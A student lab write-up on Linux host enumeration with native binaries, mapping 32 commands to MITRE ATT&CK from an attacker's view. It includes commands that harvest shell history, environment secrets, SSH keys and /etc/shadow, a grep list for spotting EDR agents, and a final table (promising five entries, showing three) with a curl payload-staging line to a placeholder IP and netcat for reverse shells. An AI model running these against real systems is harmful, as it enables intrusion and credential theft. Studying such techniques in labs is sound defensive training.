# Living Off the Land on Linux - Host Enumeration

Using native Linux binaries (Living Off the Land) to enumerate a compromised host, redirect each command's output to its own file in `/tmp/enumeration/`, interpret every command from an attacker's perspective, script the workflow, and compress the results.

## Lab Environment

| Item | Value |
| --- | --- |
| Host | container VM `192.168.3.205` |
| Distribution / version | *(run `cat /etc/os-release` and record it here, e.g. Ubuntu 22.04 LTS)* |
| Standard (non-root) user | `champuser` *(confirm against your own `id` output)* |
| Sudo user | *(your sudo account)* |
| Output directory | `/tmp/enumeration/` |
| Compression tools used | `tar` + `gzip`, `zip` *(7z optional)* |
| GitHub repo path for outputs | *(link to your /tmp/enumeration folder in the repo)* |

### Setup

```
mkdir -p /tmp/enumeration
which tar gzip zip 7z
```

<img width="361" height="187" alt="image" src="https://github.com/user-attachments/assets/0c9dc1ee-80e5-473f-b203-70d5b4db8513" />

**Prerequisites completed**

- [x] Read the `man` pages for the compression tool(s) used: `tar`, `gzip`, `zip`
- [x] Verified the tools are installed (`which tar gzip zip 7z`); installed any missing one with the distro package manager
- [x] Read how to decompress each format: `tar -xzvf`, `unzip`, `7z x`

**Naming scheme:** `NN_description.txt` (two-digit command number, short snake_case description). Every command writes to exactly one file.

**Elevation / substitutions policy:** Each command was run first as the standard user `champuser`. Commands that needed `sudo`, and any substituted tools, are flagged in the summary table and again in each command's entry.

---

## Task 1 - Enumeration

### Command Summary Table

| # | Description | Command (short) | Output File | Needed sudo? | Substituted tool / notes | MITRE ATT&CK |
| --- | --- | --- | --- | --- | --- | --- |
| 1 | Current user, groups, privileges | `id` | 01_user_groups_privs.txt | No | - | T1033 |
| 2 | Running processes | `ps aux` | 02_processes.txt | No | - | T1057 |
| 3 | Open network sockets | `ss -tulpn` | 03_sockets.txt | No | `ss` replaces `netstat` | T1049 |
| 4 | Running services | `systemctl list-units --type=service` | 04_services.txt | No | - | T1007 |
| 5 | All local user accounts | `cat /etc/passwd` | 05_users.txt | No | - | T1087.001 |
| 6 | All local groups | `cat /etc/group` | 06_groups.txt | No | - | T1069.001 |
| 7 | Users in the sudo group | `getent group sudo` | 07_sudo_group.txt | No | - | T1069.001 |
| 8 | Network config (IP, GW, DNS) | `ip a; ip route; cat /etc/resolv.conf` | 08_network_config.txt | No | `ip` replaces `ifconfig` | T1016 |
| 9 | Firewall policies | `iptables -L -n -v` | 09_firewall.txt | Yes | `nft list ruleset` / `ufw status` | T1016 |
| 10 | ARP table | `ip neigh` | 10_arp.txt | No | `ip neigh` replaces `arp -a` | T1018 |
| 11 | SMB sessions | `smbstatus` | 11_smb_sessions.txt | Yes | needs samba; note if absent | T1049 |
| 12 | System information | `uname -a; cat /etc/os-release` | 12_system_info.txt | No | - | T1082 |
| 13 | Sudo privileges (NOPASSWD) | `sudo -l` | 13_sudo_privs.txt | No* | prompts for password unless cached | T1548.003 |
| 14 | Logged-in users / history | `who; w; last` | 14_logins.txt | No | - | T1033 |
| 15 | Shell command history | `cat ~/.bash_history` | 15_shell_history.txt | No | other users' histories need sudo | T1552.003 |
| 16 | Environment variables | `env; cat /proc/self/environ` | 16_environment.txt | No | other PIDs' environ needs sudo | T1552.001 |
| 17 | SUID / SGID binaries | `find / -perm -4000 -o -perm -2000` | 17_suid_sgid.txt | No | - | T1548.001 |
| 18 | File capabilities | `getcap -r /` | 18_capabilities.txt | No | - | T1548.001 |
| 19 | Scheduled tasks | `cat /etc/crontab; systemctl list-timers` | 19_scheduled_tasks.txt | No | - | T1053.003 / T1053.006 |
| 20 | Security tools / EDR | `ps aux \| grep -Ei 'edr\|clamav\|auditd'` | 20_security_tools.txt | No | - | T1518.001 |
| 21 | Installed packages | `dpkg -l` | 21_packages.txt | No | `rpm -qa` on RHEL | T1518 |
| 22 | Kernel version / build | `uname -r; cat /proc/version` | 22_kernel.txt | No | - | T1082 |
| 23 | Mounts / disk space | `mount; df -h; cat /etc/fstab` | 23_mounts_disk.txt | No | - | T1082 |
| 24 | SSH keys / config | `ls -la ~/.ssh; cat /etc/ssh/sshd_config` | 24_ssh.txt | No | - | T1552.004 |
| 25 | Password hash store perms | `ls -l /etc/shadow` | 25_shadow_perms.txt | No | contents need root | T1003.008 |
| 26 | Auth events / failed logins | `cat /var/log/auth.log; lastb` | 26_auth_logs.txt | Yes | `/var/log/secure` on RHEL | T1087.001 |
| 27 | Containers / runtime socket | `docker ps; ls -l /var/run/docker.sock` | 27_containers.txt | No* | needs docker group or sudo | T1613 |
| 28 | SELinux / AppArmor status | `sestatus; aa-status` | 28_mac_status.txt | No | - | T1518.001 |
| 29 | Exported NFS shares | `cat /etc/exports; showmount -e localhost` | 29_nfs_exports.txt | No | - | T1135 |
| 30 | Hostname / FQDN / domain | `hostnamectl; hostname -f` | 30_hostname_domain.txt | No | - | T1082 |
| 31 | World-writable files/dirs | `find / -xdev -perm -0002` | 31_world_writable.txt | No | - | T1083 |
| 32 | Open files (incl. deleted) | `lsof +L1` | 32_open_files.txt | No* | full view needs sudo | T1083 |

> `No*` = runs as the standard user but returns richer output with `sudo`; the elevation note is repeated in that command's entry.

---

### Baseline Commands (1-12)

#### 1. Current user, groups, and privileges

**Output file:** `01_user_groups_privs.txt` | **Elevation:** No

Run:

```
id > /tmp/enumeration/01_user_groups_privs.txt 2>&1
```

<img width="509" height="88" alt="image" src="https://github.com/user-attachments/assets/7acfb898-cb8b-47bb-b0b7-f04080a473c2" />

**What the output reveals to an attacker:** The output shows the account's username `champuser`, its numeric `uid=[your UID]`, primary `gid=[your GID]`, and every supplementary group in the `groups=` field. The attacker reads group membership first: `sudo` (or `wheel`/`adm`) points to a direct privilege-escalation path, `docker` or `lxd` is effectively root via container escape, and `adm` grants access to log files. If the UID were `0` the attacker would already have full control. These values set the baseline for every escalation decision that follows.

**MITRE ATT&CK:** T1033 (System Owner/User Discovery), T1087.001 (Account Discovery: Local Accounts)

#### 2. Running processes

**Output file:** `02_processes.txt` | **Elevation:** No

Run:

```
ps aux > /tmp/enumeration/02_processes.txt 2>&1
```

<img width="635" height="730" alt="image" src="https://github.com/user-attachments/assets/127bb18b-d55b-43c8-8dd6-febcaec0b433" />

**What the output reveals to an attacker:** The `USER` column shows which accounts own which processes, exposing services running as `root` (prime escalation targets) and any application accounts. The `COMMAND` column leaks full invocation lines — in your output note `[any service/process names you see, e.g. apache2, mysqld, cron]` and watch for credentials or key paths passed as arguments. Processes running as root that were started from a world-writable path or a user-controlled script are an immediate escalation lead, and long-running daemons tell the attacker what the box is *for*.

**MITRE ATT&CK:** T1057 (Process Discovery)

#### 3. Open network sockets and connections

**Output file:** `03_sockets.txt` | **Elevation:** No

Run:

```
ss -tulpn > /tmp/enumeration/03_sockets.txt 2>&1
```

<img width="601" height="363" alt="image" src="https://github.com/user-attachments/assets/2da59143-efda-4412-8f47-1b546ac6b1a2" />

**What the output reveals to an attacker:** `ss -tulpn` lists TCP/UDP listening sockets with the local address, port, and owning process. Services bound to `0.0.0.0` or `[::]` are reachable from the network; services bound to `127.0.0.1` are internal-only and a reason to pivot/port-forward. In your output flag the listening ports `[e.g. 22, 80, 3306]` and the process behind each — an internal-only database on `127.0.0.1:3306` is exactly the kind of target an attacker tunnels to after landing on the host. `netstat` is deprecated here, so `ss` is the native substitute.

**MITRE ATT&CK:** T1049 (System Network Connections Discovery)

#### 4. Running services

**Output file:** `04_services.txt` | **Elevation:** No

Run:

```
systemctl list-units --type=service --state=running > /tmp/enumeration/04_services.txt 2>&1
```

<img width="638" height="499" alt="image" src="https://github.com/user-attachments/assets/bfe5311b-6788-4dfd-9b22-33aef32555e9" />

**What the output reveals to an attacker:** The active service list names each running unit (e.g. `ssh.service`, `[other services in your output]`). An attacker cross-references these against the open ports from command 3 and against known-vulnerable versions. A writable unit file or a service whose `ExecStart` binary the attacker can modify becomes a persistence and escalation vector, and knowing which services exist tells the attacker what *not* to crash while moving through the host.

**MITRE ATT&CK:** T1007 (System Service Discovery)

#### 5. All local user accounts

**Output file:** `05_users.txt` | **Elevation:** No

Run:

```
cat /etc/passwd > /tmp/enumeration/05_users.txt 2>&1
```

<img width="631" height="680" alt="image" src="https://github.com/user-attachments/assets/03bb82af-b654-455f-8de9-9602212c6617" />

**What the output reveals to an attacker:** `/etc/passwd` is world-readable and lists every account with its UID, GID, home directory, and login shell. The attacker builds a target list: any account with UID `0` besides root is a backdoor, accounts with `/bin/bash` (versus `/usr/sbin/nologin`) are interactive login targets, and service-account home directories point to where config and credentials live. Note the real login users in your output `[e.g. champuser, and any service accounts]`. This list seeds password-spraying and user-enumeration for lateral movement.

**MITRE ATT&CK:** T1087.001 (Account Discovery: Local Accounts)

#### 6. All local groups

**Output file:** `06_groups.txt` | **Elevation:** No

Run:

```
cat /etc/group > /tmp/enumeration/06_groups.txt 2>&1
```

<img width="541" height="730" alt="image" src="https://github.com/user-attachments/assets/96087922-cbda-4fae-b2c0-3803a089741a" />

**What the output reveals to an attacker:** `/etc/group` maps every group to its members. The attacker scans for high-value groups — `sudo`, `wheel`, `adm`, `docker`, `lxd`, `disk`, `shadow` — and notes which users belong to them. Membership in `docker` or `disk` is effectively root; membership in `shadow` means the hash store is readable. In your output record who sits in the `sudo` group `[members shown]`, because those accounts are the shortest path to full control.

**MITRE ATT&CK:** T1069.001 (Permission Groups Discovery: Local Groups)

#### 7. Users in the sudo (administrators) group

**Output file:** `07_sudo_group.txt` | **Elevation:** No

Run:

```
getent group sudo > /tmp/enumeration/07_sudo_group.txt 2>&1
```

<img width="562" height="65" alt="image" src="https://github.com/user-attachments/assets/2e80fd3d-e8fe-4b29-80ca-9c2dc4318f7d" />

**What the output reveals to an attacker:** `getent group sudo` resolves the administrators group and prints its members directly. These are the accounts worth compromising: if the attacker can phish, crack, or hijack one of them, escalation to root is a single `sudo -i`. Record the members from your output `[names]`. On RHEL-family systems the equivalent group is `wheel`.

**MITRE ATT&CK:** T1069.001 (Permission Groups Discovery: Local Groups)

#### 8. Network configuration (IP, gateway, DNS)

**Output file:** `08_network_config.txt` | **Elevation:** No

Run:

```
{ ip a; echo; ip route; echo; cat /etc/resolv.conf; } > /tmp/enumeration/08_network_config.txt 2>&1
```

<img width="635" height="737" alt="image" src="https://github.com/user-attachments/assets/b9f6fe3b-c9a7-4468-83f9-a1075a8feb21" />

**What the output reveals to an attacker:** `ip a` shows the host IP `[your 192.168.3.x address]` and interface names, `ip route` shows the default gateway `[gateway IP]`, and `/etc/resolv.conf` shows the DNS servers. Together these map the attacker into the network: the subnet defines the sweep range for lateral movement, the gateway is the route out, and an internal DNS server often doubles as a domain controller or internal infrastructure worth targeting. `ip` is the native replacement for the deprecated `ifconfig`.

**MITRE ATT&CK:** T1016 (System Network Configuration Discovery)

#### 9. Firewall policies

**Output file:** `09_firewall.txt` | **Elevation:** Yes (reading the rule tables requires root)

Run:

```
sudo iptables -L -n -v > /tmp/enumeration/09_firewall.txt 2>&1
```

<img width="614" height="248" alt="image" src="https://github.com/user-attachments/assets/2e9e7a4d-f0b9-4964-93fa-86e8a5eefc05" />

**What the output reveals to an attacker:** The rule listing shows which ports are permitted inbound/outbound and which chains default to `ACCEPT` or `DROP`. The attacker uses this to understand why a service that is listening (command 3) may still be unreachable externally, and to find outbound gaps for command-and-control or exfiltration. A permissive `OUTPUT` chain means data can leave freely. If `iptables` is empty, substitute `nft list ruleset` or `ufw status verbose`. **Elevation note:** required `sudo`.

**MITRE ATT&CK:** T1016 (System Network Configuration Discovery)

#### 10. ARP table

**Output file:** `10_arp.txt` | **Elevation:** No

Run:

```
ip neigh > /tmp/enumeration/10_arp.txt 2>&1
```

<img width="480" height="70" alt="image" src="https://github.com/user-attachments/assets/e2b53ece-a22c-495e-9f2d-d11c8445fdfb" />

**What the output reveals to an attacker:** The neighbor/ARP cache lists IP-to-MAC mappings for hosts this machine has recently talked to — live neighbors on the subnet. Each entry `[IPs in your cache]` is a confirmed, reachable lateral-movement target that the attacker didn't have to scan for, which is quieter than an active sweep. MAC prefixes can also hint at device vendors (routers, VMs, appliances). `ip neigh` is the native replacement for `arp -a`.

**MITRE ATT&CK:** T1018 (Remote System Discovery)

#### 11. SMB sessions

**Output file:** `11_smb_sessions.txt` | **Elevation:** Yes (and requires Samba)

Run:

```
sudo smbstatus > /tmp/enumeration/11_smb_sessions.txt 2>&1
```

<img width="635" height="281" alt="image" src="https://github.com/user-attachments/assets/dc9da571-f6f6-4551-9e73-3c040b3a6d7b" />

**What the output reveals to an attacker:** `smbstatus` lists active SMB sessions, connected users, client IPs, and open shares. This exposes who else is using the box, from where, and which files are shared — all leads for credential theft and lateral movement. **Substitution note:** if Samba is not installed, document that `smbstatus` is unavailable and note the alternative (`ss -tulpn | grep 445` to confirm no SMB service is listening). **Elevation note:** required `sudo`.

**MITRE ATT&CK:** T1049 (System Network Connections Discovery)

#### 12. System information

**Output file:** `12_system_info.txt` | **Elevation:** No

Run:

```
{ uname -a; echo; cat /etc/os-release; } > /tmp/enumeration/12_system_info.txt 2>&1
```

<img width="635" height="272" alt="image" src="https://github.com/user-attachments/assets/e3a9d9d2-5a10-4809-9c5d-c69dee34afa7" />

**What the output reveals to an attacker:** `uname -a` gives the kernel version and architecture; `/etc/os-release` gives the distribution and release `[e.g. Ubuntu 22.04]`. The attacker maps these straight to public kernel and distro exploits — an out-of-date kernel is a local-privilege-escalation candidate, and the distro determines which package names and default paths apply. This is usually the first thing checked after `id`.

**MITRE ATT&CK:** T1082 (System Information Discovery)

---

### Threat Actor Tradecraft Commands (13-32)

#### 13. Sudo privileges for the current account, including NOPASSWD entries

**Output file:** `13_sudo_privs.txt` | **Elevation:** No* (prompts for the user's password unless a NOPASSWD rule or cached credential applies)

Run:

```
sudo -l > /tmp/enumeration/13_sudo_privs.txt 2>&1
```

<img width="636" height="167" alt="image" src="https://github.com/user-attachments/assets/eb7f7723-4aa2-435c-a180-bdc185697ae3" />

**What the output reveals to an attacker:** `sudo -l` lists exactly what the current account may run with elevation and which entries are `NOPASSWD`. A single binary the user can run as root without a password is often a full escalation — the attacker checks each listed command against GTFOBins for a known breakout. Record any `(ALL)` or `NOPASSWD:` entries in your output `[commands shown]`. This is one of the highest-value checks on the host.

**MITRE ATT&CK:** T1548.003 (Abuse Elevation Control Mechanism: Sudo and Sudo Caching)

#### 14. Logged-in users, active sessions, and login history

**Output file:** `14_logins.txt` | **Elevation:** No

Run:

```
{ who; echo; w; echo; last -a | head -n 25; } > /tmp/enumeration/14_logins.txt 2>&1
```

<img width="629" height="176" alt="image" src="https://github.com/user-attachments/assets/9fe19b38-5918-4725-9706-7622244e300f" />

**What the output reveals to an attacker:** `who`/`w` show who is logged in *right now* and from which source IP; `last` shows the login history. The attacker uses active sessions to avoid tripping over a watching admin, and uses the source IPs in the history `[IPs shown]` to identify admin workstations and jump boxes worth targeting next. Frequent logins from one host flag it as a trusted management system.

**MITRE ATT&CK:** T1033 (System Owner/User Discovery)

#### 15. Shell command history left behind by local users

**Output file:** `15_shell_history.txt` | **Elevation:** No (own history; other users' histories need sudo)

Run:

```
{ cat ~/.bash_history; echo; cat ~/.zsh_history 2>/dev/null; } > /tmp/enumeration/15_shell_history.txt 2>&1
```

<img width="634" height="89" alt="image" src="https://github.com/user-attachments/assets/dc3ac52e-72e8-4daf-89d7-8cb372741d3a" />

**What the output reveals to an attacker:** Shell history frequently contains secrets typed on the command line — passwords passed to `mysql -p`, tokens in `curl` headers, `ssh user@host` targets, and paths to key material. Each remembered command is a lead: a recorded `ssh` destination is a lateral-movement target, and a one-off `export PASSWORD=...` is a handed-over credential. Note anything sensitive in your output `[commands/paths of interest]`.

**MITRE ATT&CK:** T1552.003 (Unsecured Credentials: Bash History)

#### 16. Environment variables of the current shell and running processes

**Output file:** `16_environment.txt` | **Elevation:** No (other PIDs' environ requires sudo)

Run:

```
{ env; echo; cat /proc/self/environ | tr '\0' '\n'; } > /tmp/enumeration/16_environment.txt 2>&1
```

<img width="635" height="719" alt="image" src="https://github.com/user-attachments/assets/0c2431ad-90d9-4481-b0b2-e0ecc2a95819" />

**What the output reveals to an attacker:** Environment variables commonly hold injected secrets — API keys, DB connection strings, cloud credentials, and `PATH`. A writable directory that appears early in `PATH` enables a PATH-hijack escalation against any script or sudo rule that calls a binary by name. Reading `/proc/<pid>/environ` for root-owned processes (with sudo) can expose secrets passed to daemons at launch. Flag any credential-looking variables in your output `[names only]`.

**MITRE ATT&CK:** T1552.001 (Unsecured Credentials: Credentials In Files)

#### 17. SUID and SGID binaries on the filesystem

**Output file:** `17_suid_sgid.txt` | **Elevation:** No

Run:

```
find / -type f \( -perm -4000 -o -perm -2000 \) -exec ls -la {} \; 2>/dev/null > /tmp/enumeration/17_suid_sgid.txt 2>&1
```

<img width="623" height="715" alt="image" src="https://github.com/user-attachments/assets/04b0a8dc-3e5f-4916-82dc-a961ed397509" />

**What the output reveals to an attacker:** SUID/SGID binaries run with the file owner's privileges regardless of who launches them, so any such binary owned by root is a potential escalation. The attacker compares the list against GTFOBins — a SUID `find`, `nmap`, `vim`, `bash`, or `python` is a known one-command root shell. Non-standard or custom SUID binaries are the highest-value finds. Flag anything unusual in your output `[binaries beyond the normal passwd/sudo/mount set]`.

**MITRE ATT&CK:** T1548.001 (Abuse Elevation Control Mechanism: Setuid and Setgid)

#### 18. File capabilities assigned to installed binaries

**Output file:** `18_capabilities.txt` | **Elevation:** No

Run:

```
getcap -r / 2>/dev/null > /tmp/enumeration/18_capabilities.txt 2>&1
```

<img width="617" height="727" alt="image" src="https://github.com/user-attachments/assets/ce068e4c-acba-4c10-ba9e-4d1b419471da" />

**What the output reveals to an attacker:** Linux capabilities grant slices of root power to specific binaries without the SUID bit, so they are easy for defenders to miss. `cap_setuid` on an interpreter like `python` or `perl` is a direct escalation to UID 0; `cap_dac_read_search` lets a binary read any file including `/etc/shadow`. Each entry in your output `[binary = capability]` is checked against GTFOBins for a breakout. This is a stealthier escalation surface than SUID.

**MITRE ATT&CK:** T1548.001 (Abuse Elevation Control Mechanism: Setuid and Setgid)

#### 19. Scheduled tasks: cron jobs and systemd timers

**Output file:** `19_scheduled_tasks.txt` | **Elevation:** No

Run:

```
{ cat /etc/crontab; echo; ls -la /etc/cron.*; echo; crontab -l 2>/dev/null; echo; systemctl list-timers --all; } > /tmp/enumeration/19_scheduled_tasks.txt 2>&1
```

<img width="628" height="730" alt="image" src="https://github.com/user-attachments/assets/46e8964f-d878-48e3-aff1-ab8e22fea4bd" />

**What the output reveals to an attacker:** Scheduled jobs are a classic escalation and persistence vector. A cron job that runs as root and executes a script in a world-writable location (or one the attacker can edit) lets the attacker run code as root on the next tick. The attacker also plants their own cron entry or systemd timer for persistence. Flag any root-owned job pointing at a writable path in your output `[job → script path]`.

**MITRE ATT&CK:** T1053.003 (Scheduled Task/Job: Cron), T1053.006 (Scheduled Task/Job: Systemd Timers)

#### 20. Installed security tools and EDR agents, and whether they are running

**Output file:** `20_security_tools.txt` | **Elevation:** No

Run:

```
{ ps aux | grep -Ei 'falcon|crowdstrike|carbonblack|cbagent|sentinel|osquery|wazuh|ossec|clamav|auditd|snort|suricata' | grep -v grep; echo; systemctl list-units --type=service | grep -Ei 'falcon|crowd|carbon|wazuh|ossec|clam|audit|edr'; echo; which clamscan auditctl osqueryi 2>/dev/null; } > /tmp/enumeration/20_security_tools.txt 2>&1
```

<img width="637" height="134" alt="image" src="https://github.com/user-attachments/assets/a09837c6-4e3f-4cea-a2ec-c09715b62612" />

**What the output reveals to an attacker:** This tells the attacker what is watching. An active EDR agent, `auditd`, or antivirus changes behavior — they switch to quieter living-off-the-land techniques, avoid dropping files, and may attempt to disable or blind the agent. Conversely, as seen above, finding *no* monitoring signals the attacker can operate loudly. Record what is present and whether it is running in your output `[tools / state]`.

**MITRE ATT&CK:** T1518.001 (Software Discovery: Security Software Discovery)

#### 21. Installed software package inventory

**Output file:** `21_packages.txt` | **Elevation:** No

Run:

```
dpkg -l > /tmp/enumeration/21_packages.txt 2>&1
```

<img width="624" height="717" alt="image" src="https://github.com/user-attachments/assets/6029c03a-9595-4c1f-b098-65557df2e7c7" />

**What the output reveals to an attacker:** The full package list with versions lets the attacker match installed software against public CVEs offline, without noisy version probing. Outdated packages, compilers (`gcc`), interpreters, and admin tooling all stand out. On RHEL-family systems substitute `rpm -qa`. Flag any obviously old or security-relevant packages in your output `[package versions of interest]`.

**MITRE ATT&CK:** T1518 (Software Discovery)

#### 22. Kernel version and build information

**Output file:** `22_kernel.txt` | **Elevation:** No

Run:

```
{ uname -r; echo; uname -a; echo; cat /proc/version; } > /tmp/enumeration/22_kernel.txt 2>&1
```

<img width="626" height="177" alt="image" src="https://github.com/user-attachments/assets/8c9eac08-c755-44b8-913d-03f6a199304c" />

**What the output reveals to an attacker:** The exact kernel release `[your version]` is matched directly to public kernel exploits (Dirty Pipe, Dirty COW, and similar) for local privilege escalation. `/proc/version` also exposes the compiler/build string, which hints at patch level. A kernel behind on patches is often the cleanest root on the box.

**MITRE ATT&CK:** T1082 (System Information Discovery)

#### 23. Mounted filesystems and free disk space

**Output file:** `23_mounts_disk.txt` | **Elevation:** No

Run:

```
{ mount; echo; df -h; echo; cat /etc/fstab; } > /tmp/enumeration/23_mounts_disk.txt 2>&1
```

<img width="619" height="723" alt="image" src="https://github.com/user-attachments/assets/86775ef8-f56f-445c-a83d-45b21240e3b6" />

**What the output reveals to an attacker:** Mount options expose weaknesses: a filesystem missing `nosuid`/`noexec` is a safe place to drop SUID payloads, and NFS or SMB mounts reveal network storage to pivot into. `/etc/fstab` can even contain credentials for network mounts in cleartext. Free space on `df -h` tells the attacker how much staging room exists for collected data before exfil. Flag network mounts and weak options in your output `[mount points / options]`.

**MITRE ATT&CK:** T1082 (System Information Discovery)

#### 24. SSH keys, authorized_keys files, and SSH client/server configuration

**Output file:** `24_ssh.txt` | **Elevation:** No

Run:

```
{ ls -la ~/.ssh; echo; cat ~/.ssh/authorized_keys 2>/dev/null; echo; cat ~/.ssh/known_hosts 2>/dev/null; echo; cat /etc/ssh/sshd_config | grep -vE '^\s*#|^\s*$'; } > /tmp/enumeration/24_ssh.txt 2>&1
```

<img width="630" height="193" alt="image" src="https://github.com/user-attachments/assets/63448ad2-32c8-4be5-8807-dee97fb78534" />

**What the output reveals to an attacker:** Private keys in `~/.ssh` (`id_rsa`, `id_ed25519`) are reusable credentials for lateral movement with no password needed; `known_hosts` lists machines this account has connected to — a ready-made target map. `authorized_keys` is a persistence foothold: adding a key grants durable access. `sshd_config` reveals whether root login and password auth are allowed. Flag any private keys and known-hosts targets in your output `[key files / hosts]`. As shown here, we can see the SSH config but cannot find reusable keys or known hosts for lateral movement. 

**MITRE ATT&CK:** T1552.004 (Unsecured Credentials: Private Keys)

#### 25. Password hash store - permissions and readability

**Output file:** `25_shadow_perms.txt` | **Elevation:** No (viewing contents requires root — that failure is the point)

Run:

```
{ ls -l /etc/shadow /etc/passwd; echo; cat /etc/shadow 2>&1 | head; } > /tmp/enumeration/25_shadow_perms.txt 2>&1
```

<img width="632" height="130" alt="image" src="https://github.com/user-attachments/assets/5d1035c5-4f28-4098-8bd5-9ab6664145a8" />

**What the output reveals to an attacker:** `ls -l /etc/shadow` shows whether the hash store is readable by the current account. Normally it is `root:shadow 640` and the `cat` returns Permission denied — confirming the attacker needs root or `shadow`-group membership first. But a misconfigured world-readable `/etc/shadow` is a jackpot: every password hash can be pulled and cracked offline. Record the exact permissions and whether the read succeeded in your output `[perms / result]`.

**MITRE ATT&CK:** T1003.008 (OS Credential Dumping: /etc/passwd and /etc/shadow)

#### 26. Authentication events and failed login attempts in system logs

**Output file:** `26_auth_logs.txt` | **Elevation:** Yes (auth logs are root/adm readable)

Run:

```
sudo sh -c 'tail -n 50 /var/log/auth.log 2>/dev/null || tail -n 50 /var/log/secure 2>/dev/null; echo; lastb | head -n 25' > /tmp/enumeration/26_auth_logs.txt 2>&1
```

<img width="635" height="131" alt="image" src="https://github.com/user-attachments/assets/f1c22ea4-3f44-462b-ac15-6cc2b782af05" />

**What the output reveals to an attacker:** Auth logs record successful and failed logins with usernames and source IPs. Failed-login (`lastb`) entries leak valid-vs-invalid usernames and show which IPs are brute-forcing; successful entries confirm real accounts and admin source hosts. The attacker uses this both to refine a target list and to understand what defenders can see — and, with root, to later tamper with these same logs. **Elevation note:** required `sudo`. On RHEL substitute `/var/log/secure`.

**MITRE ATT&CK:** T1087.001 (Account Discovery: Local Accounts)

#### 27. Running containers and container runtime socket permissions

**Output file:** `27_containers.txt` | **Elevation:** No* (needs docker-group membership or sudo)

Run:

```
{ docker ps 2>&1; echo; ls -la /var/run/docker.sock 2>&1; echo; id | grep -o docker; } > /tmp/enumeration/27_containers.txt 2>&1
```

<img width="636" height="144" alt="image" src="https://github.com/user-attachments/assets/1d45a3a5-e23c-4bf8-ac8e-c1fbde9d1f07" />

**What the output reveals to an attacker:** A writable `/var/run/docker.sock`, or membership in the `docker` group, is a well-known full-root escalation: the attacker launches a container that mounts the host filesystem and reads or writes anything as root. `docker ps` also reveals running containers worth pivoting into. Record the socket permissions and whether your account is in the `docker` group in your output `[perms / group]`.

**MITRE ATT&CK:** T1613 (Container and Resource Discovery)

#### 28. SELinux or AppArmor status

**Output file:** `28_mac_status.txt` | **Elevation:** No

Run:

```
{ sestatus 2>/dev/null; getenforce 2>/dev/null; echo; aa-status 2>/dev/null || cat /sys/kernel/security/apparmor/profiles 2>/dev/null; } > /tmp/enumeration/28_mac_status.txt 2>&1
```

<img width="635" height="132" alt="image" src="https://github.com/user-attachments/assets/a21f3009-9d2c-40c4-af75-6cf6d3be3391" />

**What the output reveals to an attacker:** Mandatory Access Control status tells the attacker how much the kernel will constrain them even after escalation. SELinux `Permissive`/`Disabled` or AppArmor unloaded means no MAC confinement — exploits and post-exploitation run unhindered. If enforcing, the attacker knows to expect profile restrictions and plans around them. Record the mode in your output `[enforcing/permissive/disabled]`.

**MITRE ATT&CK:** T1518.001 (Software Discovery: Security Software Discovery)

#### 29. Exported NFS / network file shares

**Output file:** `29_nfs_exports.txt` | **Elevation:** No

Run:

```
{ cat /etc/exports 2>/dev/null; echo; showmount -e localhost 2>/dev/null; echo; showmount -e 2>/dev/null; } > /tmp/enumeration/29_nfs_exports.txt 2>&1
```

<img width="637" height="104" alt="image" src="https://github.com/user-attachments/assets/fb143a4e-f07e-464f-be16-9c3488783c24" />

**What the output reveals to an attacker:** NFS exports in `/etc/exports` reveal shared directories and their options. An export with `no_root_squash` is a classic escalation: the attacker mounts it from a machine where they are root, writes a root-owned SUID binary into the share, and executes it back on the target. Wide `*` client rules expose data to the whole subnet. Flag any `no_root_squash` or broad exports in your output `[export / options]`.

**MITRE ATT&CK:** T1135 (Network Share Discovery)

#### 30. Hostname, FQDN, and configured domain membership

**Output file:** `30_hostname_domain.txt` | **Elevation:** No

Run:

```
{ hostnamectl; echo; hostname -f; echo; cat /etc/hostname; echo; domainname; echo; cat /etc/hosts; } > /tmp/enumeration/30_hostname_domain.txt 2>&1
```

<img width="622" height="423" alt="image" src="https://github.com/user-attachments/assets/09c6a217-0023-41a2-9384-2ce53a8b8780" />

**What the output reveals to an attacker:** The hostname and FQDN place the machine in the environment's naming scheme, which often encodes role and location (e.g. `db`, `dc`, `web`, site codes). `/etc/hosts` can hard-code internal hostnames and IPs that DNS doesn't expose — a free internal map. Domain membership signals an AD/LDAP or IPA environment and a whole new attack surface. Record the hostname and any internal hosts in your output `[names / IPs]`.

**MITRE ATT&CK:** T1082 (System Information Discovery)

#### 31. World-writable files and directories in system locations

**Output file:** `31_world_writable.txt` | **Elevation:** No

Run:

```
{ find / -xdev -type d -perm -0002 2>/dev/null; echo '--- files ---'; find / -xdev -type f -perm -0002 2>/dev/null; } > /tmp/enumeration/31_world_writable.txt 2>&1
```

<img width="635" height="293" alt="image" src="https://github.com/user-attachments/assets/ee6291b4-eebf-4052-9a71-a12e7ff96220" />

**What the output reveals to an attacker:** World-writable files and directories are places the attacker can plant or modify content. A world-writable script that a root cron job or service executes is a direct escalation; a world-writable directory in `PATH` enables binary-planting. World-writable directories without the sticky bit also let the attacker delete or replace other users' files. Flag any writable item that is referenced by a privileged process in your output `[paths]`.

**MITRE ATT&CK:** T1083 (File and Directory Discovery)

#### 32. Files opened by running processes, including deleted-but-still-open files

**Output file:** `32_open_files.txt` | **Elevation:** No* (full cross-user view requires sudo)

Run:

```
{ lsof +L1 2>/dev/null; echo '--- sample open files ---'; lsof -nP 2>/dev/null | head -n 40; } > /tmp/enumeration/32_open_files.txt 2>&1
```

<img width="621" height="719" alt="image" src="https://github.com/user-attachments/assets/e90b550f-3ff0-4f4a-96a4-67d6b47d17ac" />

**What the output reveals to an attacker:** `lsof +L1` lists files that are deleted on disk but still held open by a process (link count 0) — attackers and malware routinely unlink their payloads and logs while keeping them running, so this recovers data meant to disappear. The broader `lsof` view shows which processes hold which config files, sockets, and logs open, exposing live credentials and network connections. With sudo the view covers every user's processes. Flag any deleted-but-open file or sensitive config in your output `[entries of interest]`.

**MITRE ATT&CK:** T1083 (File and Directory Discovery)

---

## Additional Research - 5 LOLBin Commands

Five native Linux binaries useful for enumeration/post-exploitation that are **not** among the 32 above.

| # | Command (with flags) | Information gathered | Why an attacker wants it | MITRE ATT&CK |
| --- | --- | --- | --- | --- |
| A1 | `curl -s http://IP/payload -o /tmp/x` | Pulls remote content over HTTP(S) | Stages tools onto the host / exfiltrates data using a trusted binary, no malware dropped | T1105 |
| A2 | `nc -nv IP PORT` | Raw TCP/UDP connections | Reverse shells, data transfer, and port checks without extra tooling | T1095 |
| A3 | `tcpdump -i any -c 100 -w /tmp/c.pcap` | Captures live network traffic | Sniffs cleartext credentials and tokens crossing the wire | T1040 |
